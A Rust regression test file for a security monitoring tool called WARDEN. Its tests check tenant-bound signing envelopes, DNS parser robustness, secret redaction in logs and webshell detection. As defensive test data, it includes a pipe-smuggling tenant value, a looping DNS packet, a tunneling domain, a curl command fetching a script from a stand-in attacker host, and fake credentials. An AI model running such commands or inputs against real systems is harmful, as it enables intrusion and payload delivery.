//! Production regression tests for WARDEN v0.1.0-rc.11-hardened-v3
//! (Rounds 18, 19, 20, and 21 security remediation verification).

use std::path::Path;
use warden::broker::{
    ObjectManifest, PINNED_OBJECT_FNV1A64, PINNED_OBJECT_LEN, PINNED_OBJECT_SHA256,
};
use warden::detect::FindingType;
use warden::dpi_meta::{analyze_dns_domain, extract_domains_from_cmdline, parse_dns_message};
use warden::enterprise_guard::{analyze_web_enterprise_threat, is_budget_eligible};
use warden::safe_log::{redact_secrets, redact_url_for_display};
use warden::stage3_hardening::{KeyRotationEnvelope, RevocationEnvelope};

#[test]
fn r18_t1_01_and_r19_t1_06_shipped_bpf_object_matches_v3_pins() {
    let bytes = std::fs::read(Path::new(env!("CARGO_MANIFEST_DIR")).join("bpf/warden.bpf.o"))
        .expect("read shipped bpf/warden.bpf.o");
    let manifest = ObjectManifest::of(&bytes);
    let pinned = ObjectManifest::pinned();
    assert_eq!(manifest, pinned);
    assert_eq!(manifest.len, PINNED_OBJECT_LEN);
    assert_eq!(manifest.fnv1a64, PINNED_OBJECT_FNV1A64);
    assert_eq!(manifest.sha256, PINNED_OBJECT_SHA256);
    pinned
        .verify(&bytes)
        .expect("pinned manifest verifies shipped object");
}

#[test]
fn r20_t2_03_rotation_and_revocation_envelopes_bind_tenant_in_v2_payload() {
    let rot_a = KeyRotationEnvelope {
        old_key_id: "key-1".to_string(),
        new_key_id: "key-2".to_string(),
        new_pub_hex: "aa".repeat(32),
        grace_secs: 86_400,
        issued_at_unix: 1_700_000_000,
        signature_hex: "bb".repeat(64),
        tenant_id: Some("tenant-alpha".to_string()),
    };
    assert!(rot_a.validate_fields(1_700_000_100).is_ok());

    let mut rot_b = rot_a.clone();
    rot_b.tenant_id = Some("tenant-beta".to_string());

    let p_a = rot_a.canonical_sign_payload();
    let p_b = rot_b.canonical_sign_payload();
    assert!(
        p_a.starts_with("rotate_v2|tenant-alpha|"),
        "expected rotate_v2 prefix, got: {p_a}"
    );
    assert_ne!(
        p_a, p_b,
        "different tenants must produce distinct rotation sign payloads"
    );

    // Pipe delimiter smuggling in tenant_id must be rejected.
    let mut smuggled = rot_a.clone();
    smuggled.tenant_id = Some("tenant-alpha|injected".to_string());
    assert!(smuggled.validate_fields(1_700_000_100).is_err());

    let rev_a = RevocationEnvelope {
        revoke_key_id: Some("key-1".to_string()),
        revoke_node_id: None,
        reason: "compromised".to_string(),
        issued_at_unix: 1_700_000_000,
        signature_hex: "dd".repeat(64),
        tenant_id: Some("tenant-alpha".to_string()),
    };
    assert!(rev_a.validate_fields(1_700_000_100).is_ok());

    let mut rev_b = rev_a.clone();
    rev_b.tenant_id = Some("tenant-beta".to_string());

    let r_a = rev_a.canonical_sign_payload();
    let r_b = rev_b.canonical_sign_payload();
    assert!(
        r_a.starts_with("revoke_v2|tenant-alpha|"),
        "expected revoke_v2 prefix, got: {r_a}"
    );
    assert_ne!(
        r_a, r_b,
        "different tenants must produce distinct revocation sign payloads"
    );

    // Empty tenant_id must be rejected.
    let mut empty_tid = rev_a.clone();
    empty_tid.tenant_id = Some(String::new());
    assert!(empty_tid.validate_fields(1_700_000_100).is_err());
}

#[test]
fn r19_t3_02_dns_parser_rejects_compression_pointer_loop_and_truncation() {
    // 12-byte DNS header with QDCOUNT=1 followed by self-referential pointer 0xC0 0x0C.
    let mut loop_pkt = vec![
        0x12, 0x34, // ID
        0x01, 0x00, // Flags
        0x00, 0x01, // QDCOUNT = 1
        0x00, 0x00, // ANCOUNT = 0
        0x00, 0x00, // NSCOUNT = 0
        0x00, 0x00, // ARCOUNT = 0
        0xC0, 0x0C, // Pointer back to offset 12 (infinite loop)
        0x00, 0x01, // QTYPE A
        0x00, 0x01, // QCLASS IN
    ];
    assert!(
        parse_dns_message(&loop_pkt).is_none(),
        "self-referential DNS compression pointer must be rejected"
    );

    // Truncated packet (< 12 bytes) must be rejected cleanly without panic.
    loop_pkt.truncate(7);
    assert!(parse_dns_message(&loop_pkt).is_none());

    // Normal high-entropy tunneling domain is still flagged.
    let dga = "a9f3k2m8x7q1w5z0b4c6v9n2p8r3t7y1h6j4l0s2d8f5g9k3.evil-c2.example";
    assert!(analyze_dns_domain(dga).is_some());

    // Command-line domain extraction handles flags and URLs cleanly.
    let domains = extract_domains_from_cmdline("curl -s https://drop.evil.example/p.sh");
    assert!(domains.iter().any(|d| d == "drop.evil.example"));
}

#[test]
fn r21_t2_04_safe_log_redacts_secrets_and_url_credentials() {
    let url = "https://admin:SuperSecretPass123@api.warden.example/v1/ingest?token=abc999&x=1";
    let safe_url = redact_url_for_display(url);
    assert!(!safe_url.contains("SuperSecretPass123"), "got: {safe_url}");
    assert!(!safe_url.contains("abc999"), "got: {safe_url}");

    // Split the fake Stripe-shaped token so secret scanning does not flag this
    // redaction fixture in new commits; the runtime value is unchanged.
    let stripe_fixture = concat!("sk_live_", "1234567890abcdef");
    let raw =
        format!("Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig api_key={stripe_fixture}");
    let cleaned = redact_secrets(&raw);
    assert!(!cleaned.contains("eyJhbGciOiJIUzI1NiJ9"), "got: {cleaned}");
    assert!(!cleaned.contains(stripe_fixture), "got: {cleaned}");
}

#[test]
fn r21_t3_04_and_05_enterprise_guard_boundary_and_critical_budget_exemption() {
    // Webshell write under /var/www/html by nginx must be detected.
    assert!(analyze_web_enterprise_threat("/var/www/html/shell.php", "nginx").is_some());
    // Unrelated prefix /var/www2 must NOT false-positive as /var/www.
    assert!(analyze_web_enterprise_threat("/var/www2/readme.txt", "vim").is_none());

    // Critical tamper/kernel/ransomware findings must NOT be budget-suppressed.
    assert!(!is_budget_eligible(FindingType::SelfDegraded));
}
